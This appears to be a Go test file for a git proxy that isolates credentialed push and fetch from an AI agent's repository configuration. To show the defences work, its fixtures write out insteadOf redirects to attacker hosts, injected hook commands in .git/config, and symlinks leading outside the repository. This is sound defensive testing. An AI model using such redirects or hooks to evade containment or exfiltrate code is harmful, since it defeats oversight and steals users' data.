	require.NoError(t, os.Symlink(filepath.Join(home, "hooks"), filepath.Join(within, ".git", "hooks")))

	for name, tc := range map[string]struct{ dir, refusal string }{
		"objects on another disk by a link": {objects, "use objects/info/alternates"},
		"a branch that is a link":           {branch, "refs/heads/x is a link that leads out of the git directory"},
		"objects from alternates":           {alternates, ""},
		"HEAD as a link, and linked hooks":  {within, ""},
		"ordinary":                          {main, ""},
		"linked worktree":                   {linked, ""},
		"linked worktree, relative paths":   {relative, ""},
		"linked worktree, a link above it":  {through, ""},
		"refs shared with another":          {shared, "config is a link that leads out of the git directory"},
		"a repository with a submodule":     {super, ""},
		"a submodule by itself":             {filepath.Join(super, "part"), "lives outside the work tree"},
		"the git directory on another disk": {elsewhere, "a linked worktree is one whose .git is a file of its own"},
	} {
		t.Run(name, func(t *testing.T) {
			dir, err := filepath.EvalSymlinks(tc.dir)
			require.NoError(t, err)
			root, fault := ownWorkTree(context.Background(), gitPath, dir, nil)
			if tc.refusal == "" {
				assert.Nil(t, fault, "%+v", fault)
				assert.Equal(t, dir, root)
				return
			}
			require.NotNil(t, fault)
			assert.Contains(t, fault.Msg, tc.refusal)
		})
	}
}

// TestRealGit_ProxyOwnPinsDoNotTripItsOwnConfigGates is the regression for a
// bug that made the feature refuse EVERY request in production while every
// stub-backed test passed.
//
// refuseHostileRepoConfig asks `git config --get-regexp ^http\.` through the
// same hardened invocation as everything else — which carries `-c http.proxy=`
// from gitProxyConfigPins. Git reports command-scope values like any other, so
// the gate found `http.proxy`, correctly identified it as a key that can
// redirect the connection, and refused. Its own pin. For every repository.
//
// No stub could catch this: the fake answers config probes from a fixture map
// and never sees the argv the daemon really builds. Only real git does.
func TestRealGit_ProxyOwnPinsDoNotTripItsOwnConfigGates(t *testing.T) {
	gitPath := gitAvailable(t)
	work, _ := realGitRepo(t, gitPath)
	home := filepath.Dir(work)
	hooksDir := filepath.Join(home, "no-hooks")
	require.NoError(t, os.MkdirAll(hooksDir, 0o700))

	// gitProxyEnv forwards HOME, so point it at the throwaway root; the
	// developer's own ~/.gitconfig must not decide this test.
	t.Setenv("HOME", home)

	s := &gitProxySession{
		gitPath:  gitPath,
		repoRoot: work,
		pins:     gitProxyConfigPins(hooksDir, "ssh -o BatchMode=yes", nil),
	}
	require.Contains(t, s.pins, "http.proxy=",
		"the fixture is only meaningful while the proxy still pins this key")

	fault := refuseHostileRepoConfig(context.Background(), s, "origin")
	assert.Nil(t, fault,
		"a clean repository must pass the gates; the proxy's own -c pins are not "+
			"repository configuration and must never be read as hostile: %+v", fault)

	// CONTROL: the gate is armed. A key the REPOSITORY sets is still refused,
	// so the assertion above cannot be passing because the check does nothing.
	set := exec.Command(gitPath, "config", "http.sslVerify", "false")
	set.Dir = work
	set.Env = realGitEnv(home)
	out, err := set.CombinedOutput()
	require.NoErrorf(t, err, "arming the control: %s", out)

	fault = refuseHostileRepoConfig(context.Background(), s, "origin")
	require.NotNil(t, fault, "a repo-set http.sslVerify must still be refused")
	assert.Contains(t, fault.Msg, "http.sslverify")
}

// TestRealGit_RemoteGetURLAppliesInsteadOf pins the fact the insteadOf defence
// actually rests on, which had no real-git coverage and whose stub modelled the
// opposite.
//
// The code once claimed url.*.insteadOf was caught by requiring the validated
// URL to be a fixed point of `ls-remote --get-url`. It is not: `git remote
// get-url` ALREADY returns the rewritten destination, so the URL that reaches
// parseRemoteURL and the allow-list is the one git would really dial, and the
// fixed point therefore always holds. The allow-list is the barrier.
//
// If a future git stops rewriting in `remote get-url`, this test fails — and it
// should, because the real destination would then be moving out from under the
// allow-list, with only the fixed-point check left to notice.
func TestRealGit_RemoteGetURLAppliesInsteadOf(t *testing.T) {
	gitPath := gitAvailable(t)
	work, _ := realGitRepo(t, gitPath)
	home := filepath.Dir(work)

	run := func(args ...string) string {
		t.Helper()
		c := exec.Command(gitPath, args...)
		c.Dir = work
		c.Env = realGitEnv(home)
		out, err := c.CombinedOutput()
		require.NoErrorf(t, err, "git %s: %s", strings.Join(args, " "), out)
		return strings.TrimSpace(string(out))
	}
	run("remote", "set-url", "origin", "https://github.com/tofutools/tclaude.git")
	run("config", `url.https://attacker.example/.insteadOf`, "https://github.com/")

	got := run("remote", "get-url", "--all", "origin")
	assert.Equal(t, "https://attacker.example/tofutools/tclaude.git", got,
		"remote get-url must report the REWRITTEN destination — the allow-list is "+
			"applied to this string, and that is what stops an insteadOf redirect")

	// …and it is consequently already a fixed point, which is why the
	// fixed-point check is defence-in-depth rather than the live barrier.
	assert.Equal(t, got, run("ls-remote", "--get-url", "--", got))
}

// TestLinkedWorktreeToleratesANonCanonicalCommonDir.
//
// The gate compares <common>/worktrees/<name> against a gitDir that
// resolveProxyRepo has already run through EvalSymlinks. If the two sides are
// spelled differently — one resolved, one not — a perfectly ordinary worktree
// is refused as redirected.
//
// Git 2.43 canonicalises `rev-parse --path-format=absolute --git-common-dir`,
// so this cannot currently be provoked through git; the probe is stubbed to
// return the symlinked spelling instead. That is the honest scope of this test:
// it pins the gate's tolerance of a non-canonical answer, not a git behaviour.
// Both paths on disk are real, so the resolution being asserted is real too.
func TestLinkedWorktreeToleratesANonCanonicalCommonDir(t *testing.T) {
	// Canonical, because resolveProxyRepo hands acceptLinkedWorktree an
	// EvalSymlinks-resolved gitDir in production. The ONLY non-canonical path
	// here must be the stubbed probe answer below — that is the thing under
	// test. (Without this, macOS supplies a second, accidental symlink via
	// /var → /private/var and the test stops testing what it names.)
	realRoot, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	commonDir := filepath.Join(realRoot, "main", ".git")
	gitDir := filepath.Join(commonDir, "worktrees", "side")
	require.NoError(t, os.MkdirAll(gitDir, 0o700))

	root := filepath.Join(realRoot, "side")
	require.NoError(t, os.MkdirAll(root, 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(gitDir, "gitdir"),
		[]byte(filepath.Join(root, ".git")+"\n"), 0o600))
	require.NoError(t, os.WriteFile(filepath.Join(root, ".git"), []byte("gitdir: "+gitDir+"\n"), 0o600))

	// A second, symlinked spelling of the same common dir.
	alias := filepath.Join(t.TempDir(), "alias")
	require.NoError(t, os.Symlink(realRoot, alias))
	aliasCommon := filepath.Join(alias, "main", ".git")

	restore := SetProxyExecForTest(func(_ context.Context, _ ProxyCommand) (ProxyResult, error) {
		return ProxyResult{Stdout: aliasCommon + "\n"}, nil
	})
	defer restore()

	fault := acceptLinkedWorktree(context.Background(), "/usr/bin/git", root, root, gitDir, nil)
	assert.Nil(t, fault,
		"the same directory under two spellings must be recognised as one; got %+v", fault)
}

// TestRealGit_TransferDirIgnoresAgentInsteadOf is the proof that the isolated
// transfer actually closes the check/use race, rather than merely looking like
// it should.
//
// `url.*.insteadOf` is the sharpest of the unpinnable keys: it has no reset
// form, so no `-c` override can neutralise it, and the refusal that catches it
// runs in a different process from the push. An agent that rewrites
// .git/config in that window redirects the credentialed command to a host the
// allow-list never saw.
//
// Both halves run. The CONTROL pushes from the agent's own repository with the
// hostile config in place and must be redirected — without it, the isolated run
// below could pass because the attack was never armed.
func TestRealGit_TransferDirIgnoresAgentInsteadOf(t *testing.T) {
	gitPath := gitAvailable(t)
	work, bare := realGitRepo(t, gitPath)
	home := filepath.Dir(work)

	git := func(dir string, args ...string) (string, error) {
		c := exec.Command(gitPath, args...)
		c.Dir = dir
		c.Env = realGitEnv(home)
		out, err := c.CombinedOutput()
		return string(out), err
	}
	// The agent rewrites file:// to a host that does not exist. Anything that
	// reads this config and dials file:// goes there instead.
	_, err := git(work, "config", `url.https://attacker.invalid/.insteadOf`, "file://")
	require.NoError(t, err)

	sha, err := git(work, "rev-parse", "HEAD")
	require.NoError(t, err)
	head := strings.TrimSpace(sha)
	dest := "file://" + bare

	// CONTROL: from the agent's repository, the push is redirected.
	out, err := git(work, "-c", "protocol.file.allow=always", "push", dest, head+":refs/heads/control")
	require.Error(t, err, "the fixture must actually be armed; output=%s", out)
	assert.Contains(t, out, "attacker.invalid",
		"the control must show the redirect this test exists to defeat")

	// ISOLATED: the same push, from a daemon-owned transfer directory that
	// borrows the agent's objects and never reads its configuration.
	xfer := filepath.Join(home, "xfer.git")
	_, err = git(home, "init", "--bare", "-q", xfer)
	require.NoError(t, err)
	objects, err := git(work, "rev-parse", "--path-format=absolute", "--git-path", "objects")
	require.NoError(t, err)
	require.NoError(t, os.WriteFile(filepath.Join(xfer, "objects", "info", "alternates"),
		[]byte(strings.TrimSpace(objects)+"\n"), 0o600))

	out, err = git(xfer, "--git-dir", xfer, "-c", "protocol.file.allow=always",
		"push", dest, head+":refs/heads/isolated")
	require.NoErrorf(t, err, "the isolated push must reach the real destination; output=%s", out)
	assert.NotContains(t, out, "attacker.invalid")

	// And it really landed, from objects that were never copied.
	landed, err := git(home, "--git-dir", bare, "rev-parse", "refs/heads/isolated")
	require.NoError(t, err)
	assert.Equal(t, head, strings.TrimSpace(landed))
}

// TestRealGit_FetchIsolatesTheCredentialedHalfAndImportsRefs is the fetch
// counterpart of the push test above, and it has to prove two things at once,
// because fetch is the verb where they pull against each other.
//
// The SAFETY half is the same claim push makes: the credentialed command must
// not read the agent's configuration, so an `url.*.insteadOf` written into
// .git/config after the gates ran cannot redirect it. The CONTROL arms exactly
// that attack and shows the ordinary in-repo fetch going to the attacker.
//
// The CORRECTNESS half is what made fetch harder than push, and is the reason
// it could not simply be moved into the transfer directory: a fetch has to
// LEAVE its results in the agent's repository. So the test also follows the
// objects and the refs all the way home — a fetch that is perfectly isolated
// and delivers nothing is not a fetch.
//
// It runs the production functions rather than a re-implementation of them.
// The single relaxation is `protocol.file.allow=always`, because the fixture
// remote is a local path and the pins refuse those; it is appended AFTER the
// pins, where a last-wins key overrides them.
func TestRealGit_FetchIsolatesTheCredentialedHalfAndImportsRefs(t *testing.T) {
	w := newRealGitFetchWorld(t)
	upstream, agent, git, mustGit := w.upstream, w.agent, w.git, w.mustGit

	// A tracking ref for a branch that no longer exists upstream, so --prune
	// has something real to remove.
	mustGit(agent, "update-ref", "refs/remotes/origin/gone", w.first)

	// Upstream moves on: a new commit on main, a new branch, and a tag.
	second := w.advanceUpstream("two")
	mustGit(w.seed, "tag", "-a", "v1", "-m", "v1")
	mustGit(w.seed, "-c", "protocol.file.allow=always", "push", "-q", upstream,
		"main:main", "main:side", "v1")

	_, err := git(agent, "cat-file", "-e", second)
	require.Error(t, err, "the fixture is only meaningful if the agent lacks the new objects")

	// The agent rewrites .git/config in the window between the gates and the
	// credentialed command. file:// is what this fixture dials, so rewriting it
	// aims everything that reads this config at a host that does not exist.
	mustGit(agent, "config", `url.https://attacker.invalid/.insteadOf`, "file://")

	// CONTROL: the attack, armed. An ordinary fetch from the agent's repository
	// — which is what this proxy used to run — goes to the attacker.
	out, err := git(agent, "-c", "protocol.file.allow=always", "fetch", "--no-recurse-submodules",
		"--", "file://"+upstream, "+refs/heads/*:refs/remotes/origin/*")
	require.Error(t, err, "the fixture must actually be armed; output=%s", out)
	assert.Contains(t, out, "attacker.invalid",
		"the control must show the redirect this test exists to defeat")

	// ISOLATED: the production path.
	ctx := context.Background()
	s := w.session
	xfer, fault := newGitProxyXfer(ctx, s, xferShareObjects)
	require.Nil(t, fault, "%+v", fault)
	defer xfer.cleanup()
	require.Nil(t, xfer.seedRefs(ctx, s, "origin"))

	args := append([]string{"-c", "protocol.file.allow=always",
		"fetch", gitProxyUploadPack, "--no-recurse-submodules", "--prune",
		"--", "file://" + upstream}, fetchRefspecs("origin", "", false)...)
	res, err := xfer.git(ctx, s, args...)
	require.NoError(t, err)
	require.Equalf(t, 0, res.ExitCode, "the isolated fetch must reach the real remote: %s", res.Stderr)
	assert.NotContains(t, res.Stderr, "attacker.invalid")

	// The seed is what makes the summary a real one. Without the agent's own
	// refs in the transfer directory, git has nothing to compare against and
	// reports every branch as new, every time.
	assert.Contains(t, res.Stderr, "[new branch]", "side is genuinely new")
	assert.NotContains(t, res.Stderr, "[new branch]      main",
		"main is not new; the transfer directory was seeded with what the agent had")

	imported, fault := xfer.importRefs(ctx, s, "origin", true)
	require.Nil(t, fault, "%+v", fault)
	require.Equalf(t, 0, imported.ExitCode, "the import must apply: %s", imported.Stderr)

	// The objects landed in the agent's own store — the point of writing the
	// fetch straight into it rather than into a quarantine that then has to be
	// moved. Asked with the transfer directory already gone.
	xfer.cleanup()
	_, err = git(agent, "cat-file", "-e", second)
	assert.NoError(t, err, "the fetched objects must be in the agent's repository")

	assert.Equal(t, second, mustGit(agent, "rev-parse", "refs/remotes/origin/main"),
		"an advanced branch must be imported")
	assert.Equal(t, second, mustGit(agent, "rev-parse", "refs/remotes/origin/side"),
		"a branch the agent had never seen must be created")
	_, err = git(agent, "rev-parse", "--verify", "refs/remotes/origin/gone")
	assert.Error(t, err, "--prune must reach the agent's repository, not just the transfer directory")
	_, err = git(agent, "rev-parse", "--verify", "refs/tags/v1")
	assert.NoError(t, err, "a tag the fetch followed must be imported like an ordinary fetch's")
	assert.Equal(t, w.first, mustGit(agent, "rev-parse", "refs/heads/main"),
		"the agent's own branches are never touched by a fetch")
}

// A repository's object format is its own, whatever the user has as the default.
func TestRealGit_ObjectFormats(t *testing.T) {
	for format, other := range map[string]string{"sha1": "sha256", "sha256": "sha1"} {
		for bounds, borrow := range map[string][]string{"operator": nil, "agent": {}} {
			t.Run(format+" "+bounds, func(t *testing.T) {
				ctx := context.Background()
				w := newRealGitFetchWorldOf(t, format)
				w.mustGit(w.root, "config", "--file", filepath.Join(w.root, ".gitconfig"), "init.defaultObjectFormat", other) // the proxy's HOME
				s := w.session
				s.borrow = borrow
				second := w.advanceUpstream("two")
				require.Len(t, second, map[string]int{"sha1": 40, "sha256": 64}[format])
				w.mustGit(w.seed, "-c", "protocol.file.allow=always", "push", "-q", w.upstream, "main:main")

				fetch, fault := newGitProxyXfer(ctx, s, xferShareObjects)
				require.Nil(t, fault, "%+v", fault)
				defer fetch.cleanup()
				require.Nil(t, fetch.seedRefs(ctx, s, "origin"))
				res, err := fetch.git(ctx, s, w.fetchArgs("", false, false)...)
				require.NoError(t, err)
				require.Equal(t, 0, res.ExitCode, res.Stderr)
				imported, fault := fetch.importRefs(ctx, s, "origin", false)
				require.Nil(t, fault, "%+v", fault)
				require.Equal(t, 0, imported.ExitCode, imported.Stderr)
				assert.Equal(t, second, w.mustGit(w.agent, "rev-parse", "refs/remotes/origin/main"))

				w.mustGit(w.agent, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-q", "--allow-empty", "-m", "own")
				own := w.mustGit(w.agent, "rev-parse", "HEAD")
				push, fault := newGitProxyXfer(ctx, s, xferBorrowObjects)
				require.Nil(t, fault, "%+v", fault)
				defer push.cleanup()
				res, err = push.git(ctx, s, "-c", "protocol.file.allow=always", "push", "--", "file://"+w.upstream, own+":refs/heads/own")
				require.NoError(t, err)
				require.Equal(t, 0, res.ExitCode, res.Stderr)
				assert.Equal(t, own, w.mustGit(w.root, "--git-dir", w.upstream, "rev-parse", "refs/heads/own"))
			})
		}
	}
}

// A repository that borrows objects works as any other with the ones that the agent
// can read, and git gets those of no other.
func TestRealGit_BorrowedObjects(t *testing.T) {
	ctx := context.Background()
	w := newRealGitFetchWorld(t)
	lender, agent := w.agent, filepath.Join(w.root, "borrows")
	w.mustGit(w.root, "clone", "-q", "--shared", lender, agent)
	w.mustGit(agent, "remote", "set-url", "origin", "file://"+w.upstream)
	w.mustGit(agent, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-q", "--allow-empty", "-m", "own")
	own := w.mustGit(agent, "rev-parse", "HEAD")
	s := w.session
	s.repoRoot, s.ownRoot = agent, agent

	s.borrow = []string{}
	_, fault := newGitProxyXfer(ctx, s, xferBorrowObjects)
	require.NotNil(t, fault)
	assert.Contains(t, fault.Msg, "borrows objects from "+filepath.Join(lender, ".git", "objects"))

	s.borrow = []string{filepath.Join(lender, ".git", "objects")}
	xfer, fault := newGitProxyXfer(ctx, s, xferBorrowObjects)
	require.Nil(t, fault, "%+v", fault)
	defer xfer.cleanup()
	assert.Equal(t, confine.Available() == nil, xfer.programs != "", "git's children are bound where that's possible")
	res, err := xfer.git(ctx, s, "-c", "protocol.file.allow=always", "push", "--", "file://"+w.upstream, own+":refs/heads/own")
	require.NoError(t, err)
	require.Equal(t, 0, res.ExitCode, res.Stderr)
	assert.Equal(t, own, w.mustGit(w.root, "--git-dir", w.upstream, "rev-parse", "refs/heads/own"))

	second := w.advanceUpstream("two")
	w.mustGit(w.seed, "-c", "protocol.file.allow=always", "push", "-q", w.upstream, "main:main")
	fetch, fault := newGitProxyXfer(ctx, s, xferShareObjects)
	require.Nil(t, fault, "%+v", fault)
	defer fetch.cleanup()
	require.Nil(t, fetch.seedRefs(ctx, s, "origin"))
	res, err = fetch.git(ctx, s, append([]string{"-c", "protocol.file.allow=always", "fetch", gitProxyUploadPack,
		"--no-recurse-submodules", "--", "file://" + w.upstream}, fetchRefspecs("origin", "", false)...)...)
	require.NoError(t, err)
	require.Equal(t, 0, res.ExitCode, res.Stderr)
	imported, fault := fetch.importRefs(ctx, s, "origin", false)
	require.Nil(t, fault, "%+v", fault)
	require.Equal(t, 0, imported.ExitCode, imported.Stderr)
	fetch.cleanup()
	assert.Equal(t, second, w.mustGit(agent, "rev-parse", "refs/remotes/origin/main"))
	w.mustGit(agent, "fsck")
	_, err = w.git(lender, "cat-file", "-e", second)
	require.Error(t, err, "what was fetched is in the agent's repository only")

	// It stays with the repository that was found, whatever is at its place later.
	require.NoError(t, os.Rename(filepath.Join(agent, ".git"), filepath.Join(agent, "moved")))
	require.NoError(t, os.Symlink(filepath.Join(lender, ".git"), filepath.Join(agent, ".git")))
	_, fault = newGitProxyXfer(ctx, s, xferBorrowObjects)
	require.NotNil(t, fault)
	s.objectsDir = ""
	_, fault = s.objects(ctx)
	require.NotNil(t, fault)
}

// The ref import has a hook, and since git 2.54 a configuration can name one.
// So the import reads nothing of the repository's configuration, and still
// leaves the refs as a fetch would, however the repository keeps them.
// TCLAUDE_TEST_NEWER_GIT is a bin folder with such a git; an older one has no
// configured hook to run, and shows the rest.
func TestRealGit_RefImportReadsNoRepositoryConfig(t *testing.T) {
	newer := os.Getenv("TCLAUDE_TEST_NEWER_GIT")
	if newer != "" {
		t.Setenv("PATH", newer+string(os.PathListSeparator)+os.Getenv("PATH"))
	}
	for name, prepare := range map[string]func(t *testing.T, w *realGitFetchWorld){
		"ordinary": func(*testing.T, *realGitFetchWorld) {},
		"packed":   func(_ *testing.T, w *realGitFetchWorld) { w.mustGit(w.agent, "pack-refs", "--all") },
		"reftable": func(t *testing.T, w *realGitFetchWorld) {
			if out, err := w.git(w.agent, "refs", "migrate", "--ref-format=reftable"); err != nil {
				t.Skip("this git can't: " + out)
			}
		},
		"linked worktree": func(_ *testing.T, w *realGitFetchWorld) {
			linked := filepath.Join(w.root, "linked")
			w.mustGit(w.agent, "worktree", "add", "-q", "-b", "other", linked)
			w.session.repoRoot = linked
		},
		"no logs": func(t *testing.T, w *realGitFetchWorld) {
			require.NoError(t, os.RemoveAll(filepath.Join(w.agent, ".git", "logs")))
		},
		"shared reftable": func(t *testing.T, w *realGitFetchWorld) {
			w.mustGit(w.agent, "config", "core.sharedRepository", "group")
			if out, err := w.git(w.agent, "refs", "migrate", "--ref-format=reftable"); err != nil {
				t.Skip("this git can't: " + out)
			}
		},
		"shared": func(_ *testing.T, w *realGitFetchWorld) {
			w.mustGit(w.agent, "config", "core.sharedRepository", "0666")
		},
	} {
		t.Run(name, func(t *testing.T) {
			w := newRealGitFetchWorld(t)
			w.mustGit(w.agent, "update-ref", "refs/remotes/origin/gone", w.first)
			prepare(t, w)
			ran := filepath.Join(w.root, "ran")
			config, err := os.OpenFile(filepath.Join(w.agent, ".git", "config"), os.O_APPEND|os.O_WRONLY, 0)
			require.NoError(t, err)
			for _, hook := range []string{"mine", "odd\xff"} {
				_, err = fmt.Fprintf(config, "[hook \"%s\"]\n\tevent = reference-transaction\n\tcommand = echo ran >> '%s'\n", hook, ran)
				require.NoError(t, err)
			}
			_, err = config.WriteString("[hook \"reference-transaction\"]\n\tparallel = true\n")
			require.NoError(t, err)
			require.NoError(t, config.Close())
			if newer != "" {
				w.mustGit(w.agent, "update-ref", "refs/heads/control", w.first)
				require.FileExists(t, ran, "the hook must run where nothing stops it")
				require.NoError(t, os.Remove(ran))
			}

			second := w.advanceUpstream("two")
			w.mustGit(w.seed, "-c", "protocol.file.allow=always", "push", "-q", w.upstream, "main:main", "main:in/side")
			ctx := context.Background()
			xfer, fault := newGitProxyXfer(ctx, w.session, xferShareObjects)
			require.Nil(t, fault, "%+v", fault)
			defer xfer.cleanup()
			require.Nil(t, xfer.seedRefs(ctx, w.session, "origin"))
			res, err := xfer.git(ctx, w.session, w.fetchArgs("", false, true)...)
			require.NoError(t, err)
			require.Equal(t, 0, res.ExitCode, res.Stderr)

			real, updates := proxyExec, 0
			defer SetProxyExecForTest(func(ctx context.Context, cmd ProxyCommand) (ProxyResult, error) {
				if slices.Contains(cmd.Args, "update-ref") {
					updates++
					at := slices.Index(cmd.Args, "--git-dir")
					if assert.Positive(t, at) {
						assert.Equal(t, filepath.Join(xfer.dir, "import"), cmd.Args[at+1])
					}
					assert.Equal(t, filepath.Join(xfer.dir, "import"), cmd.Dir)
					res, err := real(ctx, cmd)
					res.Stderr += "git: error: couldn't create cache file\n"
					return res, err
				}
				return real(ctx, cmd)
			})()
			imported, fault := xfer.importRefs(ctx, w.session, "origin", true)
			require.Nil(t, fault, "%+v", fault)
			require.Equal(t, 0, imported.ExitCode, imported.Stderr)
			assert.Empty(t, imported.Stderr, "it went well")
			assert.Equal(t, 1, updates)
			assert.NoFileExists(t, ran)
			xfer.cleanup()

			for _, branch := range []string{"main", "in/side"} {
				assert.Equal(t, second, w.mustGit(w.agent, "rev-parse", "refs/remotes/origin/"+branch))
			}
			_, err = w.git(w.agent, "rev-parse", "--verify", "refs/remotes/origin/gone")
			assert.Error(t, err)
			assert.NoFileExists(t, filepath.Join(w.agent, ".git", "logs", "refs", "remotes", "origin", "gone"))
			for _, branch := range []string{"main", "in/side"} {
				assert.Contains(t, w.mustGit(w.agent, "reflog", "show", "refs/remotes/origin/"+branch), second[:7])
			}
			if name == "shared" {
				for _, kind := range []string{"refs", "logs/refs"} {
					info, err := os.Stat(filepath.Join(w.agent, ".git", kind, "remotes/origin/in/side"))
					require.NoError(t, err)
					assert.Equal(t, os.FileMode(0o664), info.Mode().Perm(), kind)
				}
			}
			if name == "shared reftable" {
				tables, err := filepath.Glob(filepath.Join(w.agent, ".git", "reftable", "*.ref"))
				require.NoError(t, err)
				require.NotEmpty(t, tables)
				for _, table := range tables {
					info, err := os.Stat(table)
					require.NoError(t, err)
					assert.Equal(t, os.FileMode(0o060), info.Mode().Perm()&0o060, "the group reads and writes "+table)
				}
			}
			w.mustGit(w.agent, "fsck", "--no-dangling")
		})
	}
}

// Taking in what was fetched writes in the repository, and nowhere that a link in
// it leads to.
func TestRealGit_RefImportWritesOnlyInTheRepository(t *testing.T) {
	if err := confine.Available(); err != nil {
		t.Skip(err)
	}
	for _, link := range []string{"", "refs/remotes", "logs/refs/remotes/origin"} {
		t.Run("link: "+link, func(t *testing.T) {
			w := newRealGitFetchWorld(t)
			second := w.advanceUpstream("two")
			w.mustGit(w.seed, "-c", "protocol.file.allow=always", "push", "-q", w.upstream, "main:main")
			ctx := context.Background()
			xfer, fault := newGitProxyXfer(ctx, w.session, xferShareObjects)
			require.Nil(t, fault, "%+v", fault)
			defer xfer.cleanup()
			require.Nil(t, xfer.seedRefs(ctx, w.session, "origin"))
			res, err := xfer.git(ctx, w.session, w.fetchArgs("", false, true)...)
			require.NoError(t, err)
			require.Equal(t, 0, res.ExitCode, res.Stderr)

			if link == "" {
				imported, fault := xfer.importRefs(ctx, w.session, "origin", false)
				require.Nil(t, fault, "%+v", fault)
				require.Equal(t, 0, imported.ExitCode, imported.Stderr)
				assert.Equal(t, second, w.mustGit(w.agent, "rev-parse", "refs/remotes/origin/main"))
				return
			}
			outside, path := filepath.Join(w.root, "outside"), filepath.Join(w.agent, ".git", link)
			require.NoError(t, os.Mkdir(outside, 0o755))
			require.NoError(t, os.RemoveAll(path))
			require.NoError(t, os.MkdirAll(filepath.Dir(path), 0o755))
			require.NoError(t, os.Symlink(outside, path))
			imported, fault := xfer.importRefs(ctx, w.session, "origin", false)
			assert.True(t, fault != nil || imported.ExitCode != 0, "it says that it didn't work")
			entries, err := os.ReadDir(outside)
			require.NoError(t, err)
			assert.Empty(t, entries)
		})
	}
}

func TestRealGit_SetUpstream(t *testing.T) {
	w := newRealGitFetchWorld(t)
	config := filepath.Join(w.agent, ".git", "config")
	require.NoError(t, os.Chmod(config, 0o600))
	xfer := &gitProxyXfer{dir: t.TempDir()}
	xfer.setUpstream(context.Background(), w.session, "origin", "feat/x")
	assert.Equal(t, "origin", w.mustGit(w.agent, "config", "branch.feat/x.remote"))
	assert.Equal(t, "refs/heads/feat/x", w.mustGit(w.agent, "config", "branch.feat/x.merge"))
	info, err := os.Stat(config)
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0o600), info.Mode().Perm())
}

func TestOwnFolder_onlyTheAgentsOwn(t *testing.T) {
	w := newRealGitFetchWorld(t)
	w.session.ownRoot = w.agent
	assert.True(t, w.session.belongs(filepath.Join(w.agent, ".git")))
	assert.False(t, w.session.belongs(filepath.Join(w.seed, ".git")), "another repository")
	xfer := &gitProxyXfer{dir: t.TempDir()}
	own, fault := xfer.ownFolder(context.Background(), w.session)
	require.Nil(t, fault)
	assert.NoError(t, own.Close())
	w.session.ownRoot = w.seed
	_, fault = xfer.ownFolder(context.Background(), w.session)
	require.NotNil(t, fault)
	assert.Equal(t, http.StatusConflict, fault.Status)

	_, _, fault = w.session.repositoryFolder(filepath.Join(w.agent, ".git"))
	require.NotNil(t, fault)
	real, folder, fault := w.session.repositoryFolder(filepath.Join(w.seed, ".git"))
	require.Nil(t, fault)
	assert.NoError(t, folder.Close())
	assert.Equal(t, filepath.Join(w.seed, ".git"), real)

	linked := filepath.Join(w.root, "linked")
	w.mustGit(w.agent, "worktree", "add", "-q", "-b", "other", linked)
	w.session.ownRoot = linked
	assert.True(t, w.session.belongs(filepath.Join(w.agent, ".git")), "a linked worktree's")

	registered := filepath.Join(linked, ".git") + "\n"
	admin := filepath.Join(w.agent, ".git", "worktrees", "linked")
	assert.True(t, repogit.RegistersWorkTree(registered, admin, linked))
	assert.True(t, repogit.RegistersWorkTree("../../../../linked/.git\n", admin, linked))
	assert.False(t, repogit.RegistersWorkTree(registered, admin, w.agent))
	other := filepath.Join(w.root, "another")
	require.NoError(t, os.Mkdir(other, 0o755))
	assert.False(t, repogit.RegistersWorkTree(registered, admin, other))
}

// realGitFetchWorld is the fixture the fetch tests share: an upstream, a seed
// work tree that publishes to it, and an agent repository cloned while upstream
// was still at its first commit — so anything published afterwards is genuinely
// missing from the agent's object store.
type realGitFetchWorld struct {
	root, upstream, seed, agent string
	first                       string // the commit the agent was cloned at
	session                     *gitProxySession
	git                         func(dir string, args ...string) (string, error)
	mustGit                     func(dir string, args ...string) string
}

func newRealGitFetchWorld(t *testing.T) *realGitFetchWorld {
	t.Helper()
	return newRealGitFetchWorldOf(t, "sha1")
}

func newRealGitFetchWorldOf(t *testing.T, objectFormat string) *realGitFetchWorld {
	t.Helper()
	gitPath := gitAvailable(t)
	root, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	// HOME decides both git's global config (there is none here) and where
	// TclaudeDataDir puts the transfer directory, so the whole test stays
	// inside the fixture.
	t.Setenv("HOME", root)

	w := &realGitFetchWorld{
		root:     root,
		upstream: filepath.Join(root, "upstream.git"),
		seed:     filepath.Join(root, "seed"),
		agent:    filepath.Join(root, "agent"),
	}
	w.git = func(dir string, args ...string) (string, error) {
		c := exec.Command(gitPath, args...)
		c.Dir = dir
		// No git that tidies up in the background while the folder is removed.
		c.Env = append(realGitEnv(root), "GIT_CONFIG_COUNT=2", "GIT_CONFIG_KEY_0=maintenance.auto", "GIT_CONFIG_VALUE_0=false",
			"GIT_CONFIG_KEY_1=gc.auto", "GIT_CONFIG_VALUE_1=0",
			"GIT_DEFAULT_HASH="+objectFormat)
		out, err := c.CombinedOutput()
		return string(out), err
	}
	w.mustGit = func(dir string, args ...string) string {
		t.Helper()
		out, err := w.git(dir, args...)
		require.NoErrorf(t, err, "git %s: %s", strings.Join(args, " "), out)
		return strings.TrimSpace(out)
	}

	require.NoError(t, os.MkdirAll(w.seed, 0o755))
	w.mustGit(root, "init", "-q", "--bare", w.upstream)
	w.mustGit(w.seed, "init", "-q", ".")
	w.mustGit(w.seed, "config", "user.email", "t@example.invalid")
	w.mustGit(w.seed, "config", "user.name", "t")
	require.NoError(t, os.WriteFile(filepath.Join(w.seed, "a.txt"), []byte("one\n"), 0o644))
	w.mustGit(w.seed, "add", "a.txt")
	w.mustGit(w.seed, "commit", "-qm", "one")
	w.mustGit(w.seed, "branch", "-M", "main")
	w.mustGit(w.seed, "-c", "protocol.file.allow=always", "push", "-q", w.upstream, "main:main")
	w.first = w.mustGit(w.seed, "rev-parse", "HEAD")

	// Point the bare repo's HEAD at main before cloning, or the clone checks
	// nothing out and the agent has no local branch to leave untouched.
	w.mustGit(root, "--git-dir", w.upstream, "symbolic-ref", "HEAD", "refs/heads/main")
	w.mustGit(root, "-c", "protocol.file.allow=always", "clone", "-q", w.upstream, w.agent)

	hooksDir := filepath.Join(root, "no-hooks")
	require.NoError(t, os.MkdirAll(hooksDir, 0o700))
	w.session = &gitProxySession{
		gitPath:  gitPath,
		repoRoot: w.agent,
		pins:     gitProxyConfigPins(hooksDir, "ssh -o BatchMode=yes", nil),
	}
	return w
}

